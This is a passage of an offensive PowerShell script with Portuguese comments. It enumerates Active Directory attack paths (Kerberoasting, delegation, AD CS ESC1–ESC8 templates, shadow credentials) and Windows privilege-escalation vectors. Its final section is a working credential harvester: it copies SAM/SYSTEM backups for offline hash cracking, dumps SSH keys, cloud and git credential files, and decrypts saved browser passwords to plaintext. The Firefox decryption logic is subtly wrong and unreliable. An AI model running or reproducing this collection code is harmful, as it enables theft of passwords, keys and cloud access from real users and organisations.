    function Get-AdsiProp($result, [string]$prop) { if ($result.Properties[$prop] -and $result.Properties[$prop].Count -gt 0) { return $result.Properties[$prop][0] }; return $null }
    Try-Sec "DCs DO DOMINIO" { [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().DomainControllers | Select-Object Name,IPAddress | Out-File $Out -Append -Encoding utf8 }
    Try-Sec "SPNs REGISTRADOS (Kerberoast)" { $spns = Search-ADNative -Filter "(&(objectCategory=user)(servicePrincipalName=*))" -Properties "samaccountname","serviceprincipalname"; foreach ($s in $spns) { $name = Get-AdsiProp $s "samaccountname"; $spnList = $s.Properties["serviceprincipalname"] -join "; "; Add-Finding -Category "Kerberoastable" -Item $name -Detail $spnList -Severity Medium } }
    Try-Sec "AS-REP ROASTABLE" { $asrep = Search-ADNative -Filter "(&(objectCategory=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" -Properties "samaccountname"; foreach ($u in $asrep) { $name = Get-AdsiProp $u "samaccountname"; Add-Finding -Category "AS-REP Roastable" -Item $name -Detail "DONT_REQ_PREAUTH (0x400000)" -Severity High } }
    Try-Sec "DELEGACAO" {
        $unconstrained = Search-ADNative -Filter "(&(objectCategory=user)(userAccountControl:1.2.840.113556.1.4.803:=524288))" -Properties "samaccountname"; foreach ($u in $unconstrained) { $name = Get-AdsiProp $u "samaccountname"; Add-Finding -Category "Delegation" -Item $name -Detail "Unconstrained" -Severity High }
        $constrained = Search-ADNative -Filter "(&(objectCategory=user)(msDS-AllowedToDelegateTo=*))" -Properties "samaccountname","msDS-AllowedToDelegateTo"; foreach ($u in $constrained) { $name = Get-AdsiProp $u "samaccountname"; $targets = $u.Properties["msds-allowedtodelegateto"] -join "; "; Add-Finding -Category "Delegation" -Item $name -Detail "Constrained -> $targets" -Severity High }
        $protocolTrans = Search-ADNative -Filter "(&(objectCategory=user)(userAccountControl:1.2.840.113556.1.4.803:=16777216))" -Properties "samaccountname"; foreach ($u in $protocolTrans) { $name = Get-AdsiProp $u "samaccountname"; Add-Finding -Category "Delegation" -Item $name -Detail "Protocol Transition" -Severity High }
        $rbcd = Search-ADNative -Filter "(&(objectCategory=user)(msDS-AllowedToActOnBehalfOfOtherIdentity=*))" -Properties "samaccountname"; foreach ($u in $rbcd) { $name = Get-AdsiProp $u "samaccountname"; Add-Finding -Category "Delegation" -Item $name -Detail "RBCD (user)" -Severity High }
        $rbcdComp = Search-ADNative -Filter "(&(objectCategory=computer)(msDS-AllowedToActOnBehalfOfOtherIdentity=*))" -Properties "samaccountname","dnshostname"; foreach ($c in $rbcdComp) { $name = Get-AdsiProp $c "samaccountname"; $dns = Get-AdsiProp $c "dnshostname"; Add-Finding -Category "Delegation" -Item $name -Detail "RBCD (computer) - $dns" -Severity High }
    }
    Try-Sec "GPOs APLICADAS" { gpresult /r | Out-File $Out -Append -Encoding utf8 }

    # AD CS (Active Directory Certificate Services) -- ataques ESC1-ESC8
    # Enumera CAs do dominio, templates de certificado e permissoes vulneraveis
    Try-Sec "AD CS (CERTIFICATE SERVICES)" {
        "=== Enterprise CAs ===" | Out-File $Out -Append -Encoding utf8
        try {
            $configNC = ([adsi]"LDAP://RootDSE").configurationNamingContext
            # Enumera CAs registradas no AD
            $caSearcher = [adsisearcher]"(&(objectClass=pKIEnrollmentService))"
            $caSearcher.SearchRoot = [adsi]"LDAP://CN=Enrollment Services,CN=Public Key Services,CN=Services,$configNC"
            $caSearcher.PropertiesToLoad.AddRange(@("cn","dnshostname","certificatetemplates"))
            $cas = $caSearcher.FindAll()
            foreach ($ca in $cas) {
                $caName = ($ca.Properties["cn"] | Select-Object -First 1)
                $caHost = ($ca.Properties["dnshostname"] | Select-Object -First 1)
                $templates = $ca.Properties["certificatetemplates"] -join "; "
                "CA: $caName ($caHost)" | Out-File $Out -Append -Encoding utf8
                "  Templates: $templates" | Out-File $Out -Append -Encoding utf8
                Add-Finding -Category "AD CS" -Item "Enterprise CA" -Detail "$caName em $caHost" -Severity Info
            }

            # Enumera templates de certificado e verifica permissoes perigosas
            "=== Certificate Templates ===" | Out-File $Out -Append -Encoding utf8
            $tplSearcher = [adsisearcher]"(objectClass=pKICertificateTemplate)"
            $tplSearcher.SearchRoot = [adsi]"LDAP://CN=Certificate Templates,CN=Public Key Services,CN=Services,$configNC"
            $tplSearcher.PropertiesToLoad.AddRange(@("cn","mspki-certificate-name-flag","mspki-enrollment-flag","pkiextendedkeyusage","mspki-ra-signature","ntsecuritydescriptor"))
            $tpls = $tplSearcher.FindAll()
            foreach ($tpl in $tpls) {
                $tplName = ($tpl.Properties["cn"] | Select-Object -First 1)
                $nameFlag = ($tpl.Properties["mspki-certificate-name-flag"] | Select-Object -First 1)
                $enrollFlag = ($tpl.Properties["mspki-enrollment-flag"] | Select-Object -First 1)
                $eku = $tpl.Properties["pkiextendedkeyusage"] -join "; "
                $raSignature = ($tpl.Properties["mspki-ra-signature"] | Select-Object -First 1)

                # ESC1: ENROLLEE_SUPPLIES_SUBJECT (flag 1) + Client Auth EKU + sem RA signature
                $suppliesSubject = ($nameFlag -band 1) -eq 1
                $hasClientAuth = $eku -match '1\.3\.6\.1\.5\.5\.7\.3\.2' -or $eku -match '1\.3\.6\.1\.4\.1\.311\.20\.2\.2' -or (-not $eku)
                $noRA = (-not $raSignature) -or ($raSignature -eq 0)

                if ($suppliesSubject -and $hasClientAuth -and $noRA) {
                    "  [!] $tplName -> ESC1: ENROLLEE_SUPPLIES_SUBJECT + Client Auth + sem RA" | Out-File $Out -Append -Encoding utf8
                    Add-Finding -Category "AD CS ESC1" -Item $tplName -Detail "Template permite especificar SAN (Subject Alternative Name) + Client Auth EKU + sem RA -- impersonacao de qualquer usuario" -Severity Critical
                }

                # ESC2: Any Purpose EKU (2.5.29.37.0) ou SubCA
                if ($eku -match '2\.5\.29\.37\.0') {
                    "  [!] $tplName -> ESC2: Any Purpose EKU" | Out-File $Out -Append -Encoding utf8
                    Add-Finding -Category "AD CS ESC2" -Item $tplName -Detail "Template com Any Purpose EKU -- pode ser usado para qualquer fim" -Severity High
                }

                # ESC3: Enrollment Agent -- permite requisitar certificados em nome de outros
                $isEnrollmentAgent = $eku -match '1\.3\.6\.1\.4\.1\.311\.20\.2\.1'
                if ($isEnrollmentAgent -and $noRA) {
                    "  [!] $tplName -> ESC3: Certificate Request Agent EKU" | Out-File $Out -Append -Encoding utf8
                    Add-Finding -Category "AD CS ESC3" -Item $tplName -Detail "Enrollment Agent EKU -- pode emitir certificados em nome de outros usuarios" -Severity Critical
                }

                # ESC4: Template ACL -- verificar se grupos amplos podem editar o template
                try {
                    $tplSD = $tpl.Properties["ntsecuritydescriptor"]
                    if ($tplSD) {
                        $sdBytes = $tplSD | Select-Object -First 1
                        if ($sdBytes -is [byte[]]) {
                            $sd = New-Object System.Security.AccessControl.RawSecurityDescriptor($sdBytes, 0)
                            foreach ($ace in $sd.DiscretionaryAcl) {
                                $sidStr = $ace.SecurityIdentifier.Translate([System.Security.Principal.NTAccount]).Value
                                if ($sidStr -match 'Everyone|Authenticated Users|Domain Users|Users' -and $ace.AceType -match 'Allow') {
                                    $mask = $ace.AccessMask
                                    if ($mask -band 0x00040000) {  # WriteDacl
                                        "  [!] $tplName -> ESC4: $sidStr pode modificar DACL do template" | Out-File $Out -Append -Encoding utf8
                                        Add-Finding -Category "AD CS ESC4" -Item $tplName -Detail "$sidStr tem WriteDacl no template -- pode alterar permissoes" -Severity Critical
                                    }
                                    if ($mask -band 0x00000002) {  # WriteProperty
                                        "  [!] $tplName -> ESC4: $sidStr pode escrever propriedades do template" | Out-File $Out -Append -Encoding utf8
                                        Add-Finding -Category "AD CS ESC4" -Item $tplName -Detail "$sidStr tem WriteProperty -- pode modificar template" -Severity High
                                    }
                                }
                            }
                        }
                    }
                } catch { }

                "$tplName | NameFlag=$nameFlag | EnrollFlag=$enrollFlag | EKU=$eku | RA=$raSignature" | Out-File $Out -Append -Encoding utf8
            }

            # ESC6: EDITF_ATTRIBUTESUBJECTALTNAME2 -- flag na CA que permite qualquer SAN
            foreach ($ca in $cas) {
                $caName = ($ca.Properties["cn"] | Select-Object -First 1)
                try {
                    $caFlags = certutil -config "$caName" -getreg policy\EditFlags 2>$null
                    if ($caFlags -match 'EDITF_ATTRIBUTESUBJECTALTNAME2') {
                        "  [!] $caName -> ESC6: EDITF_ATTRIBUTESUBJECTALTNAME2 habilitado" | Out-File $Out -Append -Encoding utf8
                        Add-Finding -Category "AD CS ESC6" -Item $caName -Detail "EDITF_ATTRIBUTESUBJECTALTNAME2 permite especificar SAN em qualquer request -- impersonacao" -Severity Critical
                    }
                } catch { }
            }

            # ESC8: HTTP Enrollment endpoint (sem HTTPS = relay NTLM)
            foreach ($ca in $cas) {
                $caHost = ($ca.Properties["dnshostname"] | Select-Object -First 1)
                $caName = ($ca.Properties["cn"] | Select-Object -First 1)
                if ($caHost) {
                    try {
                        $httpUrl = "http://$caHost/certsrv/"
                        $req = [System.Net.WebRequest]::Create($httpUrl)
                        $req.Timeout = 3000
                        $req.Method = "HEAD"
                        $resp = $req.GetResponse()
                        if ($resp.StatusCode -eq 200 -or $resp.StatusCode -eq 401) {
                            "  [!] $caName -> ESC8: HTTP enrollment em $httpUrl" | Out-File $Out -Append -Encoding utf8
                            Add-Finding -Category "AD CS ESC8" -Item $caName -Detail "Enrollment HTTP sem TLS em $httpUrl -- vulneravel a NTLM relay" -Severity Critical
                        }
                        $resp.Close()
                    } catch { }
                }
            }
        } catch { "[info] AD CS: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }

        # Shadow Credentials: msDS-KeyCredentialLink em objetos do AD
        "=== Shadow Credentials (msDS-KeyCredentialLink) ===" | Out-File $Out -Append -Encoding utf8
        try {
            $kcSearcher = [adsisearcher]"(msDS-KeyCredentialLink=*)"
            $kcSearcher.PropertiesToLoad.AddRange(@("cn","distinguishedname","msds-keycredentiallink"))
            $kcResults = $kcSearcher.FindAll()
            foreach ($kc in $kcResults) {
                $dn = ($kc.Properties["distinguishedname"] | Select-Object -First 1)
                $kcl = ($kc.Properties["msds-keycredentiallink"] | Select-Object -First 1)
                "  $dn -> KeyCredentialLink presente" | Out-File $Out -Append -Encoding utf8
                Add-Finding -Category "Shadow Credentials" -Item $dn -Detail "msDS-KeyCredentialLink definido -- possivel persistence ou takeover" -Severity High
            }
        } catch { }

        # Certificados no cert store local com chave privada exportavel
        "=== Certificados locais com chave privada ===" | Out-File $Out -Append -Encoding utf8
        foreach ($store in @("Cert:\CurrentUser\My","Cert:\LocalMachine\My")) {
            try {
                $certs = Get-ChildItem $store -ErrorAction SilentlyContinue | Where-Object { $_.HasPrivateKey }
                foreach ($c in $certs) {
                    $exportable = $false
                    try { $exportable = $c.PrivateKey.CspKeyContainerInfo.Exportable } catch { }
                    "$store :: Subject=$($c.Subject) | Thumbprint=$($c.Thumbprint) | Exportable=$exportable | NotAfter=$($c.NotAfter)" | Out-File $Out -Append -Encoding utf8
                    if ($exportable) { Add-Finding -Category "Certificate" -Item $c.Subject -Detail "Chave privada EXPORTAVEL em $store -- Thumbprint=$($c.Thumbprint)" -Severity High }
                    else { Add-Finding -Category "Certificate" -Item $c.Subject -Detail "Chave privada presente em $store -- Thumbprint=$($c.Thumbprint)" -Severity Medium }
                }
            } catch { }
        }
    }
}

# ============================================================
# 10. PRIVESC ADICIONAL -- vetores avancados de escalacao de privilegios
#    SDDL de servicos (permissoes inseguras), tarefas agendadas com binarios gravaveis,
#    chaves Run/RunOnce com alvos gravaveis, exclusoes do Defender, WSUS sem TLS,
#    PSModulePath gravavel, shares SMB gravaveis, IFEO debugger hijack, LSA Protection
# ============================================================
# Analisa o SDDL (Security Descriptor) de cada servico para encontrar permissoes
# que permitam a grupos amplos (Everyone/Users) modificar o servico (Write Property / Generic All)
Try-Sec "SDDL DE SERVICOS" { Get-CimInstance Win32_Service | ForEach-Object { $svcName = $_.Name; $sddlRaw = sc.exe sdshow $svcName 2>$null; if ($sddlRaw) { $sddl = ($sddlRaw -join ''); $matches2 = [regex]::Matches($sddl, '\(A;;([A-Z]+);;;(WD|AU|BU)\)'); foreach ($m in $matches2) { $rights = $m.Groups[1].Value; $sid = $m.Groups[2].Value; if ($rights -match 'WP|GA') { $sidName = switch ($sid) { "WD" {"Everyone"}; "AU" {"Authenticated Users"}; "BU" {"Users"} }; Add-Finding -Category "Insecure Service Permission" -Item $svcName -Detail "$sidName : $rights" -Severity High } } } } }
Try-Sec "TAREFAS AGENDADAS COM ACTION GRAVAVEL" { Get-ScheduledTask -ErrorAction SilentlyContinue | ForEach-Object { $task = $_; foreach ($action in $task.Actions) { $exeRaw = $action.Execute; if (-not $exeRaw) { continue }; $exePath = Get-ServiceExe $exeRaw; if (-not $exePath) { continue }; $exePath = [Environment]::ExpandEnvironmentVariables($exePath.Trim('"')); if (Test-Path $exePath -PathType Leaf -ErrorAction SilentlyContinue) { $writable = Test-BroadWrite -Path $exePath; if ($writable) { Add-Finding -Category "Scheduled Task Writable Target" -Item $task.TaskName -Detail $exePath -Severity High } } } } }
Try-Sec "REGISTRO - RUN / RUNONCE" { $runKeys = "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run","HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce","HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run","HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run","HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"; foreach ($rk in $runKeys) { $entries = Get-ItemProperty $rk -ErrorAction SilentlyContinue; if ($entries) { "---- $rk ----" | Out-File $Out -Append -Encoding utf8; $entries | Out-File $Out -Append -Encoding utf8; $entries.PSObject.Properties | Where-Object { $_.Name -notmatch '^PS' } | ForEach-Object { $exe = Get-ServiceExe $_.Value; if ($exe -and (Test-Path $exe -PathType Leaf -ErrorAction SilentlyContinue)) { $writable = Test-BroadWrite -Path $exe; if ($writable) { Add-Finding -Category "Autorun Writable Target" -Item "$rk\$($_.Name)" -Detail $exe -Severity High } } } } } }
Try-Sec "EXCLUSOES DO DEFENDER" { $mp = Get-MpPreference -ErrorAction SilentlyContinue; if ($mp) { "Exclusion Paths: $($mp.ExclusionPath -join '; ')" | Out-File $Out -Append -Encoding utf8; foreach ($ep in $mp.ExclusionPath) { if ($ep -and (Test-Path $ep -ErrorAction SilentlyContinue)) { $writable = Test-BroadWrite -Path $ep; if ($writable) { Add-Finding -Category "AV Exclusion Writable" -Item $ep -Detail "Exclusao gravavel - bypass de deteccao" -Severity High } } } } }
Try-Sec "WSUS VIA HTTP" { $wu = Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate" -ErrorAction SilentlyContinue; if ($wu -and $wu.WUServer -and $wu.WUServer -match '^http://') { Add-Finding -Category "Privesc" -Item "WSUS sem TLS" -Detail $wu.WUServer -Severity High } }
Try-Sec "PSModulePath GRAVAVEL" { $env:PSModulePath -split ';' | Where-Object { $_ -and (Test-Path $_ -ErrorAction SilentlyContinue) } | ForEach-Object { $dir = $_; $writable = Test-BroadWrite -Path $dir; if ($writable) { Add-Finding -Category "Writable PSModulePath" -Item $dir -Detail "Hijack de modulo PowerShell" -Severity High } } }
Try-Sec "SHARES SMB GRAVAVEIS" { Get-SmbShare -ErrorAction SilentlyContinue | ForEach-Object { $share = $_.Name; try { $access = Get-SmbShareAccess -Name $share -ErrorAction SilentlyContinue; if ($access) { $access | Out-File $Out -Append -Encoding utf8; $broad = $access | Where-Object { $_.AccessControlType -eq 'Allow' -and $_.AccessRight -match 'Full|Change' -and $_.AccountName -match 'Everyone|Authenticated Users|BUILTIN\\Users|Todos|Usu.rios' }; foreach ($b in $broad) { Add-Finding -Category "Share Writable" -Item $share -Detail "$($b.AccountName) : $($b.AccessRight)" -Severity Medium } } } catch { } } }
Try-Sec "IFEO (Debugger)" { $ifeoPath = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options"; if (Test-Path $ifeoPath) { Get-ChildItem $ifeoPath -ErrorAction SilentlyContinue | ForEach-Object { $prop = Get-ItemProperty $_.PSPath -ErrorAction SilentlyContinue; if ($prop.Debugger) { Add-Finding -Category "IFEO Debugger Hijack" -Item $_.PSChildName -Detail ($prop.Debugger -join ", ") -Severity High } } } }
Try-Sec "LSA PROTECTION (RunAsPPL)" { $lsa = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -ErrorAction SilentlyContinue; if ($lsa.RunAsPPL -ne 1) { Add-Finding -Category "Hardening" -Item "LSA Protection desabilitada" -Detail "RunAsPPL != 1" -Severity Medium } }

# COM Hijacking: busca CLSIDs no registro do usuario que apontam para DLLs inexistentes
# Se o CLSID e carregado por um processo privilegiado, podemos colocar nossa DLL no lugar
Try-Sec "COM HIJACKING" {
    "=== CLSIDs com DLLs inexistentes (HKCU InprocServer32) ===" | Out-File $Out -Append -Encoding utf8
    $comCount = 0
    try {
        $clsids = Get-ChildItem "HKCU:\Software\Classes\CLSID" -ErrorAction SilentlyContinue
        foreach ($clsid in $clsids) {
            $inproc = Get-ItemProperty "$($clsid.PSPath)\InprocServer32" -ErrorAction SilentlyContinue
            if ($inproc -and $inproc.'(default)') {
                $dllPath = [Environment]::ExpandEnvironmentVariables($inproc.'(default)')
                if ($dllPath -and -not (Test-Path $dllPath -ErrorAction SilentlyContinue)) {
                    "$($clsid.PSChildName) -> $dllPath (INEXISTENTE)" | Out-File $Out -Append -Encoding utf8
                    Add-Finding -Category "COM Hijack" -Item $clsid.PSChildName -Detail "DLL inexistente: $dllPath -- pode ser substituida" -Severity High
                    $comCount++
                    if ($comCount -ge 50) { "[...] limite de 50 CLSIDs atingido" | Out-File $Out -Append -Encoding utf8; break }
                }
            }
        }
    } catch { }
    # Tambem verifica CLSIDs do sistema que apontam para locais gravaveis
    try {
        Get-ChildItem "HKLM:\Software\Classes\CLSID" -ErrorAction SilentlyContinue | Select-Object -First 500 | ForEach-Object {
            $inproc = Get-ItemProperty "$($_.PSPath)\InprocServer32" -ErrorAction SilentlyContinue
            if ($inproc -and $inproc.'(default)') {
                $dllPath = [Environment]::ExpandEnvironmentVariables($inproc.'(default)')
                if ($dllPath -and (Test-Path $dllPath -ErrorAction SilentlyContinue)) {
                    $writable = Test-BroadWrite -Path $dllPath
                    if ($writable) {
                        "$($_.PSChildName) -> $dllPath (GRAVAVEL)" | Out-File $Out -Append -Encoding utf8
                        Add-Finding -Category "COM Hijack" -Item $_.PSChildName -Detail "DLL gravavel: $dllPath" -Severity High
                    }
                }
            }
        }
    } catch { }
}

# WMI Event Subscriptions: mecanismo de persistence comum em APTs
# Verifica __EventFilter, __EventConsumer, __FilterToConsumerBinding
Try-Sec "WMI PERSISTENCE" {
    "=== WMI Event Subscriptions ===" | Out-File $Out -Append -Encoding utf8
    try {
        $filters = Get-CimInstance -Namespace root/subscription -ClassName __EventFilter -ErrorAction SilentlyContinue
        $consumers = Get-CimInstance -Namespace root/subscription -ClassName __EventConsumer -ErrorAction SilentlyContinue
        $bindings = Get-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding -ErrorAction SilentlyContinue
        if ($filters) {
            foreach ($f in $filters) {
                "Filter: $($f.Name) | Query: $($f.Query)" | Out-File $Out -Append -Encoding utf8
                Add-Finding -Category "WMI Persistence" -Item "EventFilter: $($f.Name)" -Detail "Query=$($f.Query)" -Severity High
            }
        }
        if ($consumers) {
            foreach ($c in $consumers) {
                $type = $c.CimClass.CimClassName
                $detail = switch ($type) {
                    'CommandLineEventConsumer' { "Cmd=$($c.CommandLineTemplate)" }
                    'ActiveScriptEventConsumer' { "Script=$($c.ScriptText | Select-Object -First 100)" }
                    default { $type }
                }
                "Consumer: $($c.Name) [$type] | $detail" | Out-File $Out -Append -Encoding utf8
                Add-Finding -Category "WMI Persistence" -Item "Consumer: $($c.Name)" -Detail "$type -- $detail" -Severity High
            }
        }
        if ($bindings) {
            foreach ($b in $bindings) {
                "Binding: $($b.Filter) -> $($b.Consumer)" | Out-File $Out -Append -Encoding utf8
            }
        }
        if (-not $filters -and -not $consumers) { "[info] Nenhuma WMI event subscription encontrada" | Out-File $Out -Append -Encoding utf8 }
    } catch { "[info] WMI subscriptions: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# Named Pipes: lista todos os pipes nomeados e destaca os com ACLs abertas (impersonation vector)
Try-Sec "NAMED PIPES" {
    "=== Pipes nomeados ===" | Out-File $Out -Append -Encoding utf8
    try {
        $pipes = [System.IO.Directory]::GetFiles("\\.\pipe\")
        $pipes | Sort-Object | Out-File $Out -Append -Encoding utf8
        "Total: $($pipes.Count) pipes" | Out-File $Out -Append -Encoding utf8
        # Pipes de interesse para pentest
        $interestingPipes = $pipes | Where-Object { $_ -match 'spoolss|efsrpc|lsass|samr|netlogon|wkssvc|srvsvc|atsvc|browser|trkwks|ntsvcs|eventlog|svcctl|winreg' }
        if ($interestingPipes) {
            "=== Pipes de interesse ===" | Out-File $Out -Append -Encoding utf8
            foreach ($p in $interestingPipes) {
                $p | Out-File $Out -Append -Encoding utf8
                Add-Finding -Category "Named Pipe" -Item ($p -replace '^\\\\.\\pipe\\', '') -Detail "Pipe exposto -- potencial para impersonation ou coerced auth" -Severity Info
            }
        }
    } catch { "[info] Named pipes: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
}

# DLL Search Order Hijack: para processos comuns, verifica se carregam DLLs de diretorios gravaveis
Try-Sec "DLL SEARCH ORDER HIJACK" {
    "=== Processos com DLLs em diretorios gravaveis ===" | Out-File $Out -Append -Encoding utf8
    try {
        $procs = Get-Process -ErrorAction SilentlyContinue | Where-Object { $_.Path -and $_.Path -notmatch '\\Windows\\System32\\' } | Select-Object -First 50
        foreach ($proc in $procs) {
            try {
                $modules = $proc.Modules | Where-Object { $_.FileName -and $_.FileName -notmatch '\\Windows\\' -and $_.FileName -notmatch '\\Microsoft\.NET\\' }
                foreach ($mod in $modules) {
                    $dir = Split-Path $mod.FileName -Parent
                    if ($dir -and (Test-Path $dir -ErrorAction SilentlyContinue)) {
                        $writable = Test-BroadWrite -Path $dir
                        if ($writable) {
                            "$($proc.Name) (PID $($proc.Id)) -> $($mod.FileName) em diretorio GRAVAVEL: $dir" | Out-File $Out -Append -Encoding utf8
                            Add-Finding -Category "DLL Hijack" -Item "$($proc.Name):$($mod.ModuleName)" -Detail "Dir gravavel: $dir -- PID $($proc.Id)" -Severity High
                        }
                    }
                }
            } catch { }
        }
    } catch { }
}

# ============================================================
# 11. CREDENCIAIS ADICIONAIS NATIVAS -- coleta extensiva de credenciais
#    SAM/SYSTEM backups (para cracking offline), chaves SSH, credenciais cloud (AWS/Azure/GCP/K8s),
#    .git-credentials/.netrc, browsers (Chrome/Edge/Brave/Opera/Firefox via SQLite+DPAPI),
#    SNMP community strings, Outlook/IMAP profiles, variaveis de ambiente com segredos,
#    conexao strings no registro, FileZilla/WinSCP/MobaXterm/HeidiSQL, logs de instalacao
# ============================================================
# Tenta copiar backups do SAM e SYSTEM (se acessiveis) para cracking offline de hashes NTLM
Try-Sec "BACKUP SAM/SYSTEM (copia)" { $hiveBackups = "C:\Windows\repair\SAM","C:\Windows\repair\SYSTEM","C:\Windows\System32\config\RegBack\SAM","C:\Windows\System32\config\RegBack\SYSTEM"; foreach ($hb in $hiveBackups) { if (Test-Path $hb) { $dest = Join-Path $DumpDir ("{0}_{1}" -f (Split-Path $hb -Leaf), (Get-Date -Format "HHmmss")); try { Copy-Item $hb $dest -Force -ErrorAction Stop; Add-Finding -Category "SAM/SYSTEM Backup Exposed" -Item $hb -Detail "Copiado para $dest" -Severity Critical } catch { Add-Finding -Category "SAM/SYSTEM Backup Exposed" -Item $hb -Detail "Presente mas copia falhou: $($_.Exception.Message)" -Severity Critical } } } }
Try-Sec "CHAVES SSH" { $sshDirs = @("$env:USERPROFILE\.ssh","$env:ALLUSERSPROFILE\ssh") | Where-Object { $_ }; foreach ($sd in $sshDirs) { if (Test-Path $sd) { $keys = Get-ChildItem $sd -Recurse -ErrorAction SilentlyContinue -Include "id_rsa","id_ed25519","id_ecdsa","id_dsa","*.pem","*.ppk"; if ($keys) { foreach ($k in $keys) { $head = Get-Content $k.FullName -TotalCount 5 -ErrorAction SilentlyContinue; $hasPass = $false; if ($head -and ($head | Select-Object -First 1) -match 'ENCRYPTED') { $hasPass = $true }; Add-Finding -Category "SSH Private Key" -Item $k.FullName -Detail "Tipo: $($head | Select-Object -First 1) | Passphrase: $(if ($hasPass) {'SIM'} else {'NAO/desconhecido'})" -Severity High; "---- $($k.FullName) ----" | Out-File $Out -Append -Encoding utf8; $head | Out-File $Out -Append -Encoding utf8 } } } } }
Try-Sec "CLOUD CREDS" { $cloudFiles = @(@{Path="$env:USERPROFILE\.aws\credentials";Provider="AWS"},@{Path="$env:USERPROFILE\.aws\config";Provider="AWS config"},@{Path="$env:USERPROFILE\.azure\accessTokens.json";Provider="Azure CLI"},@{Path="$env:APPDATA\gcloud\credentials.db";Provider="GCP"},@{Path="$env:USERPROFILE\.kube\config";Provider="Kubernetes"}); foreach ($cf in $cloudFiles) { if ($cf.Path -and (Test-Path $cf.Path)) { "---- $($cf.Path) [Provider: $($cf.Provider)] ----" | Out-File $Out -Append -Encoding utf8; try { $content = Get-Content $cf.Path -ErrorAction Stop -Raw; $content | Out-File $Out -Append -Encoding utf8; $secretLines = Get-SecretLines -Path $cf.Path -Patterns @('aws_access_key_id','aws_secret_access_key','access_token','client_secret','token','password','key'); foreach ($sl in $secretLines) { Add-Finding -Category "Cloud Credential File" -Item $cf.Path -Detail "$($cf.Provider): $sl" -Severity Critical }; if (-not $secretLines) { Add-Finding -Category "Cloud Credential File" -Item $cf.Path -Detail "Provider: $($cf.Provider)" -Severity High } } catch { } } } }
Try-Sec "GIT CREDENTIALS / .netrc" { try { $gitCreds = Get-ChildItem "$env:USERPROFILE" -Filter ".git-credentials" -Recurse -Depth 3 -ErrorAction SilentlyContinue } catch { $gitCreds = $null }; if ($gitCreds) { foreach ($gc in $gitCreds) { $content = Get-Content $gc.FullName -ErrorAction SilentlyContinue; $content | Out-File $Out -Append -Encoding utf8; foreach ($line in $content) { if ($line.Trim()) { Add-Finding -Category "Git Credentials File" -Item $gc.FullName -Detail $line.Trim() -Severity Critical } } } }; foreach ($n in @("$env:USERPROFILE\.netrc","$env:USERPROFILE\_netrc") | Where-Object { $_ }) { if (Test-Path $n) { Get-Content $n -ErrorAction SilentlyContinue | Out-File $Out -Append -Encoding utf8; $secretLines = Get-SecretLines -Path $n -Patterns @('password','login','machine','token'); foreach ($sl in $secretLines) { Add-Finding -Category ".netrc File" -Item $n -Detail $sl -Severity Critical } } } }
Try-Sec "BROWSER CREDENTIALS (SQLite nativo + DPAPI)" {
    $browserTargets = @(@{Path="$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data";Name="Chrome"},@{Path="$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data";Name="Edge"},@{Path="$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data\Default\Login Data";Name="Brave"},@{Path="$env:APPDATA\Opera Software\Opera Stable\Login Data";Name="Opera"})
    foreach ($bt in $browserTargets) { if ($bt.Path -and (Test-Path $bt.Path)) { $dest = Join-Path $DumpDir ("LoginData_{0}_{1}.sqlite" -f $bt.Name, (Get-Date -Format "HHmmss")); try { Copy-Item $bt.Path $dest -Force -ErrorAction Stop; $reader = New-Object WinEnumNative.SqliteReader($dest); $rows = $reader.ReadTable("logins"); $reader.Dispose(); $count = 0; foreach ($r in $rows) { $url = $r["origin_url"]; $user = $r["username_value"]; $pwdBlob = $r["password_value"]; $plain = $null; if ($pwdBlob -is [byte[]] -and $pwdBlob.Length -gt 0) { $dec = Unprotect-Dpapi -Data $pwdBlob; if ($dec) { $plain = [System.Text.Encoding]::UTF8.GetString($dec) } }; "$($bt.Name) | $url | user=$user | pass=$(if ($plain) { $plain } else { '(nao decriptado)' })" | Out-File $Out -Append -Encoding utf8; Add-Finding -Category "Browser Credential" -Item $bt.Name -Detail "URL=$url User=$user Pass=$(if ($plain) { $plain } else { '(DPAPI falhou)' })" -Severity Critical; $count++ }; if ($count -eq 0) { Add-Finding -Category "Browser Credential" -Item $bt.Name -Detail "Login Data presente mas 0 entradas lidas" -Severity Low } } catch { "[info] $($bt.Name): falha ao ler Login Data: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 } } }
    $ffProfile = "$env:APPDATA\Mozilla\Firefox\Profiles"; if (Test-Path $ffProfile) { Get-ChildItem $ffProfile -Directory -ErrorAction SilentlyContinue | ForEach-Object { $prof = $_.FullName; $loginsJson = Join-Path $prof "logins.json"; if (Test-Path $loginsJson) { try { $j = Get-Content $loginsJson -Raw | ConvertFrom-Json; foreach ($login in $j.logins) { $enc = $login.encrypted; $plain = $null; if ($enc -match '^v1[01](.+)$') { try { $b = [Convert]::FromBase64String($enc); if ($b.Length -gt 3) { $payload = New-Object byte[] ($b.Length - 3); [Array]::Copy($b, 3, $payload, 0, $payload.Length); $dec = Unprotect-Dpapi -Data $payload; if ($dec) { $plain = [System.Text.Encoding]::UTF8.GetString($dec) } } } catch { } }; "Firefox | host=$($login.hostname) | user=$($login.usernameField) | pass=$(if ($plain) { $plain } else { '(nao decriptado)' })" | Out-File $Out -Append -Encoding utf8; Add-Finding -Category "Firefox Credential" -Item $login.hostname -Detail "User=$($login.usernameField) Pass=$(if ($plain) { $plain } else { '(decrypt falhou)' })" -Severity High } } catch { "[info] Firefox: falha ao parsear logins.json: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 } } } }
}
